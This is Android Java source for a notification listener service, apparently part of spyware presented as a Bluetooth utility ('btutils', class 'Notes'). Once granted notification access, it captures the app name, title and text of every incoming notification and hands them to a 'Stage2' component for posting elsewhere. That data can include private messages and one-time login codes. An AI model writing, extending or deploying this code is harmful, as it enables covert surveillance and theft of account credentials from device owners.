package com.btutils.tool;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;

/**
 * Relays incoming notifications. Needs the listener to be switched on by hand
 * in Settings, so it stays silent until that is done.
 */
public class Notes extends NotificationListenerService {

    private static final long MIN = 2500L;
    private static long last;

    @Override
    public void onListenerConnected() {
        android.util.Log.e("btspam", "notes connected");
    }

    @Override
    public void onListenerDisconnected() {
        android.util.Log.e("btspam", "notes disconnected");
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        if (sbn == null) return;
        long now = System.currentTimeMillis();
        if (now - last < MIN) return;
        last = now;

        try {
            Notification n = sbn.getNotification();
            if (n == null) return;
            Bundle x = n.extras;
            String app = sbn.getPackageName();
            String title = str(x, Notification.EXTRA_TITLE);
            String body = str(x, Notification.EXTRA_TEXT);
            if (title.isEmpty() && body.isEmpty()) return;

            String out = "```\n" + app + "\n" + title + "\n" + body + "\n```";
            if (out.length() > 1800) out = out.substring(0, 1800) + "\n```";
            relay(out);
        } catch (Throwable t) {
            android.util.Log.e("btspam", "note fail", t);
        }
    }

    private void relay(final String out) {
        new Thread(new Runnable() {
            public void run() {
                try {
                    Stage2.boot(getApplicationContext());
                    Stage2.post(out);
                } catch (Throwable t) {
                    android.util.Log.e("btspam", "note fail", t);
                }
            }
        }).start();
    }

    private static String str(Bundle b, String key) {
        Object o = b == null ? null : b.getCharSequence(key);
        return o == null ? "" : o.toString();
    }
}
